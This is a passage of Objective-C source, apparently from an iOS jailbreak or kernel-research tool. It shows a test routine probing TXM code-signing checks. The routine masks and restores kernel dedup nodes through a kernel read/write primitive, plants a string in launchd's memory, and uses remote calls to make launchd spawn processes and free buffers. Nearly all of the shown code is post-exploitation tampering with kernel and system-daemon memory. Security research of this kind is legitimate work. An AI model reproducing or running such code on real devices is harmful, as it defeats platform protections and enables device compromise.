                        label, (unsigned long)cms.length, (unsigned long)dedupBefore, nMask);

                int localMmapRet = -999, localMmapErrno = 0;
                int localSpawnRet = -999;
                int32_t localChildExitSt = -1;
                BOOL localChildExited = NO;

                @try {
                    // 2. Local mmap PROT_EXEC (in our process; no launchd involved).
                    KPXTSetDurableStage([NSString stringWithFormat:@"local_mmap label=%@", label]);
                    int mfd = open(execPath.fileSystemRepresentation, O_RDONLY | O_CLOEXEC);
                    if (mfd >= 0) {
                        size_t mapLen = (srcExecSize < 0x40000) ? (size_t)srcExecSize : (size_t)0x40000;
                        void *mp = mmap(NULL, mapLen, PROT_READ | PROT_EXEC, MAP_PRIVATE, mfd, 0);
                        if (mp != MAP_FAILED) {
                            localMmapRet = 0;
                            munmap(mp, mapLen);
                        } else {
                            localMmapRet = -1;
                            localMmapErrno = errno;
                        }
                        close(mfd);
                    } else {
                        localMmapRet = -2;
                        localMmapErrno = errno;
                    }
                    KPXTOut(report, @"[%@] local mmap(PROT_EXEC): ret=%d errno=%d", label, localMmapRet, localMmapErrno);

                    // Sequential read-only KRW dedup snapshot (nothing running in background).
                    KPXTSetDurableStage([NSString stringWithFormat:@"dedup_after_mmap label=%@", label]);
                    NSUInteger dedupAfterMmap = KPTXDedupListNodes(slide, nil);
                    KPXTOut(report, @"[%@] dedup after local mmap = %lu (delta=%ld)", label,
                            (unsigned long)dedupAfterMmap, (long)((long)dedupAfterMmap - (long)dedupBefore));

                    // 3. Local posix_spawn with --child-probe (exits immediately with _exit(0)).
                    KPXTSetDurableStage([NSString stringWithFormat:@"local_spawn label=%@ (TXM_RISK_%@ profLen=%lu)",
                                         label, isTrig ? @"TRIGGER" : @"SAFE", (unsigned long)cms.length]);
                    pid_t cpid = 0;
                    char * const argvLocal[3] = { (char *)execPath.fileSystemRepresentation, (char *)"--child-probe", NULL };
                    localSpawnRet = posix_spawn(&cpid, execPath.fileSystemRepresentation, NULL, NULL, argvLocal, NULL);
                    if (localSpawnRet == 0 && cpid > 0) {
                        localSpawnOKRuns++;
                        for (int w = 0; w < 20; w++) {
                            int st = 0;
                            pid_t wp = waitpid(cpid, &st, WNOHANG);
                            if (wp == cpid) {
                                localChildExited = YES;
                                localChildExitSt = st;
                                break;
                            }
                            usleep(20000);
                        }
                        if (!localChildExited) {
                            kill(cpid, SIGKILL);
                            int st2 = 0;
                            waitpid(cpid, &st2, 0);
                            localChildExitSt = st2;
                        }
                    }
                    KPXTOut(report, @"[%@] local posix_spawn: ret=%d childPid=%d exited=%d st=0x%x",
                            label, localSpawnRet, (int)cpid, localChildExited, (unsigned int)(localChildExitSt & 0xffff));

                    KPXTSetDurableStage([NSString stringWithFormat:@"dedup_after_local_spawn label=%@", label]);
                    NSUInteger dedupAfterLocal = KPTXDedupListNodes(slide, nil);
                    KPXTOut(report, @"[%@] dedup after local spawn = %lu", label, (unsigned long)dedupAfterLocal);

                    // 4. Sequential synchronous launchd spawn via proven helper (with --kphelper arg).
                    if (ldAvailable && !ldBroken && setjmpFn) {
                        KPXTSetDurableStage([NSString stringWithFormat:@"ld_spawn_call label=%@ (TXM_RISK_%@ profLen=%lu)",
                                             label, isTrig ? @"TRIGGER" : @"SAFE", (unsigned long)cms.length]);
                        KPXTWriteTraceSync([NSString stringWithFormat:@"ABOUT_TO_LD_SPAWN %@ isTrig=%d cmsLen=%lu",
                                            label, isTrig, (unsigned long)cms.length]);

                        BOOL planted = KPRPlantString(&ls, setjmpFn, pathAddr, execPath.UTF8String, report, "txm2.exec_p");
                        if (planted) {
                            KPRSpawnResult sr = (KPRSpawnResult){0};
                            sr.spawnRet = -999;
                            NSMutableString *wrep = [[NSMutableString alloc] init];
                            uint64_t extraArgs[1] = { helperArgAddr };
                            KPRLaunchdSpawnAndCapture(&ls, fnAdjust, lbuf, pathAddr, extraArgs, 1,
                                                      docsDir, [NSString stringWithFormat:@"tx%lu", (unsigned long)ri],
                                                      600, YES, &sr, wrep);
                            if (sr.spawnRet == 0) ldSpawnOKRuns++;
                            NSString *trimmedOut = [sr.childOutput stringByTrimmingCharactersInSet:NSCharacterSet.whitespaceAndNewlineCharacterSet];
                            KPXTOut(report, @"[%@] sync launchd posix_spawn: called=%d ret=%d pid=%d wait=%d st=0x%x running=%d havePending=%d out=%@",
                                    label, sr.called, sr.spawnRet, (int)sr.childPid, sr.haveWait,
                                    (unsigned int)(sr.waitStatus & 0xffff), sr.stillRunning, ls.havePending,
                                    trimmedOut.length ? trimmedOut : @"(empty)");
                            if (!sr.called || !ls.havePending) {
                                ldBroken = YES;
                                KPXTOut(report, @"[%@] launchd RemoteCall pending/timeout anomaly — disabling further launchd spawns (session cleanup in @finally)", label);
                                if (wrep.length) [report appendString:wrep];
                            }
                        } else {
                            ldBroken = YES;
                            KPXTOut(report, @"[%@] plant execPath failed — disabling launchd spawns", label);
                        }
                    }

                    KPXTSetDurableStage([NSString stringWithFormat:@"post_spawn_check label=%@", label]);
                } @finally {
                    NSUInteger restoredOK = KPXTRestoreMaskedNodes(maskAddrs, maskOrigs, nMask, bulkActive);
                    KPXTSetDurableStage([NSString stringWithFormat:@"unmask_done label=%@ restored=%lu/%d", label, (unsigned long)restoredOK, nMask]);
                    [[NSFileManager defaultManager] removeItemAtPath:bDir error:nil];
                }

                NSUInteger dedupAfterAll = KPTXDedupListNodes(slide, nil);
                KPXTOut(report, @"[%@] SUMMARY dedup %lu -> %lu (delta=%ld) safeOrTrig=%@", label,
                        (unsigned long)dedupBefore, (unsigned long)dedupAfterAll,
                        (long)((long)dedupAfterAll - (long)dedupBefore), isTrig ? @"TRIG" : @"SAFE");
                if ((long)dedupAfterAll > (long)dedupBefore) dedupPosDeltaRuns++;
                if (isTrig) trigCompleted++; else safeCompleted++;

                if (ldBroken && lsStarted && !ls.havePending) {
                    // Session needs restore; break to @finally to restore thread cleanly before doing more.
                    KPXTOut(report, @"[%@] session havePending=0 — stopping run loop to restore launchd thread now", label);
                    break;
                }
            }
            finalVerdict = ldAvailable ? @"SEQUENTIAL_TEST_COMPLETE_NO_REBOOT" : @"SEQUENTIAL_LOCAL_ONLY_NO_REBOOT";
            summaryText = [NSString stringWithFormat:
                @"Completed safe=%lu trig=%lu | ldOK=%d ldSpawnOK=%lu localSpawnOK=%lu dedupPos=%lu",
                (unsigned long)safeCompleted, (unsigned long)trigCompleted, (int)ldAvailable,
                (unsigned long)ldSpawnOKRuns, (unsigned long)localSpawnOKRuns, (unsigned long)dedupPosDeltaRuns];
        } @finally {
            if (lsStarted && ls.active) {
                if (lbuf && ls.havePending) {
                    uint64_t freeFn = KPRTargetFn(KPRFnAddr("free"), ldFnAdjust);
                    uint64_t fa[1] = { lbuf };
                    uint64_t fr = 0;
                    NSMutableString *frep = [[NSMutableString alloc] init];
                    KPRSessionCall(&ls, freeFn, fa, 1, NULL, 0, 5000, &fr, frep, "txm2.free");
                    lbuf = 0;
                }
                NSMutableString *srep2 = [[NSMutableString alloc] init];
                BOOL clean = KPRSessionStop(&ls, srep2, "txm2-ld");
                lsStarted = NO;
                KPXTOut(report, @"launchd session stop restore: clean=%d\n%@", clean, srep2);
            }
        }
    } @finally {
        KPS3EndBulkSession(bulkActive, report);
    }

    self.statusSummary = summaryText ?: finalVerdict;
    self.lastRunPassed = (safeCompleted > 0 && trigCompleted > 0 && !ldBroken);
    KPXTOut(report, @"VERDICT: %@", finalVerdict);
    [KPLog.shared clearBreadcrumb];
    KPXTSetDurableStage([NSString stringWithFormat:@"module_completed verdict=%@", finalVerdict]);
    return report;
}

@end
